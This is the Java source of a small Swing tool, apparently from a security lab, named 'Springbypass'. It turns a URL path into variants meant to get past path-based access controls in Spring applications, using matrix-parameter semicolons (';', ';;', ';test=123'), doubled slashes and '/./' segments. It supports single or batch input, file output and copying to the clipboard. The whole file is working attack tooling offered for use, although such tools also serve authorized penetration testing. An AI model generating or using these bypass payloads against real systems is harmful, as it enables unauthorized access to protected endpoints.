import javax.swing.*;
import javax.swing.filechooser.FileNameExtensionFilter;
import java.awt.*;
import java.awt.datatransfer.StringSelection;
import java.io.*;
import java.util.*;
import java.util.List;

public class Springbypass {

    public static List<String> genBypassPayload(String originPath) {
        Set<String> payloadSet = new LinkedHashSet<>();
        String raw = originPath.trim().replaceAll("^/+", "").replaceAll("/+$", "");
        if (raw.isEmpty()) {
            return new ArrayList<>();
        }
        String base = "/" + raw;
        String[] arr = raw.split("/");

        if (arr.length < 2) {
            payloadSet.add(base);
            return new ArrayList<>(payloadSet);
        }

        String p1 = "/" + arr[0] + "/;/" + String.join("/", Arrays.copyOfRange(arr, 1, arr.length));
        payloadSet.add(p1);
        String p2 = "/" + arr[0] + "/;;/" + String.join("/", Arrays.copyOfRange(arr, 1, arr.length));
        payloadSet.add(p2);
        String p3 = "/" + arr[0] + ";test=123/;/" + String.join("/", Arrays.copyOfRange(arr, 1, arr.length));
        payloadSet.add(p3);
        String p4 = "/" + arr[0] + "//" + String.join("/", Arrays.copyOfRange(arr, 1, arr.length));
        payloadSet.add(p4);
        String p5 = "/" + arr[0] + "/./" + String.join("/", Arrays.copyOfRange(arr, 1, arr.length));
        payloadSet.add(p5);
        String p6 = "/" + arr[0] + "/;//" + String.join("/", Arrays.copyOfRange(arr, 1, arr.length));
        payloadSet.add(p6);
        payloadSet.add(base);

        return new ArrayList<>(payloadSet);
    }

    private JFrame frame;
    private JTextField batchPathField;
    private JTextField singleInputField;
    private JTextArea resultArea;

    public Springbypass() {
        initGUI();
    }

    private void initGUI() {
        frame = new JFrame("WestSec-Bright Justice Laboratory-Springbypass(v1.0)");
        frame.setSize(900, 600);
        frame.setDefaultCloseOperation(JFrame.EXIT_ON_CLOSE);
        frame.setLayout(new BorderLayout(10, 10));
        frame.setLocationRelativeTo(null);

        JPanel panel1 = new JPanel();
        panel1.setLayout(new FlowLayout(FlowLayout.CENTER, 10, 5));
        batchPathField = new JTextField(50);
        JButton btn1 = new JButton("Select File");
        JButton btn2 = new JButton("Batch Run");
        panel1.add(batchPathField);
        panel1.add(btn1);
        panel1.add(btn2);

        JPanel panel2 = new JPanel();
        panel2.setLayout(new FlowLayout(FlowLayout.CENTER, 10, 5));
        JLabel label = new JLabel("Path:");
        singleInputField = new JTextField(50);
        JButton btn3 = new JButton("Generate");
        JButton btn4 = new JButton("Copy All");
        panel2.add(label);
        panel2.add(singleInputField);
        panel2.add(btn3);
        panel2.add(btn4);

        JPanel top = new JPanel();
        top.setLayout(new BoxLayout(top, BoxLayout.Y_AXIS));
        top.add(panel1);
        top.add(panel2);

        resultArea = new JTextArea();
        JScrollPane scroll = new JScrollPane(resultArea);

        frame.add(top, BorderLayout.NORTH);
        frame.add(scroll, BorderLayout.CENTER);

        btn1.addActionListener(e -> selectBatchFile());
        btn2.addActionListener(e -> batchRun());
        btn3.addActionListener(e -> singleGen());
        btn4.addActionListener(e -> copyAll());
    }

    private void selectBatchFile() {
        JFileChooser chooser = new JFileChooser();
        FileNameExtensionFilter filter = new FileNameExtensionFilter("TXT", "txt");
        chooser.setFileFilter(filter);
        int ret = chooser.showOpenDialog(frame);
        if (ret == JFileChooser.APPROVE_OPTION) {
            batchPathField.setText(chooser.getSelectedFile().getAbsolutePath());
        }
    }

    private void batchRun() {
        String path = batchPathField.getText().trim();
        File file = new File(path);
        if (!file.exists()) {
            JOptionPane.showMessageDialog(frame, "File not found");
            return;
        }

        Set<String> all = new LinkedHashSet<>();
        try (BufferedReader br = new BufferedReader(new FileReader(file))) {
            String line;
            while ((line = br.readLine()) != null) {
                line = line.trim();
                if (!line.isEmpty()) {
                    all.addAll(genBypassPayload(line));
                }
            }

            List<String> res = new ArrayList<>(all);
            String content = String.join("\n", res);
            resultArea.setText(content);

            try (FileWriter fw = new FileWriter("path_results.txt")) {
                fw.write(content);
            }

            JOptionPane.showMessageDialog(frame, "OKAY");

        } catch (Exception ex) {
            JOptionPane.showMessageDialog(frame, "Error");
        }
    }

    private void singleGen() {
        String origin = singleInputField.getText().trim();
        if (origin.isEmpty()) {
            JOptionPane.showMessageDialog(frame, "Input path");
            return;
        }
        List<String> list = genBypassPayload(origin);
        resultArea.setText(String.join("\n", list));
    }

    private void copyAll() {
        String content = resultArea.getText().trim();
        if (content.isEmpty()) {
            JOptionPane.showMessageDialog(frame, "Empty");
            return;
        }
        StringSelection selection = new StringSelection(content);
        Toolkit.getDefaultToolkit().getSystemClipboard().setContents(selection, null);
        JOptionPane.showMessageDialog(frame, "Copied");
    }

    public void start() {
        frame.setVisible(true);
    }

    public static void main(String[] args) {
        SwingUtilities.invokeLater(() -> new Springbypass().start());
    }
}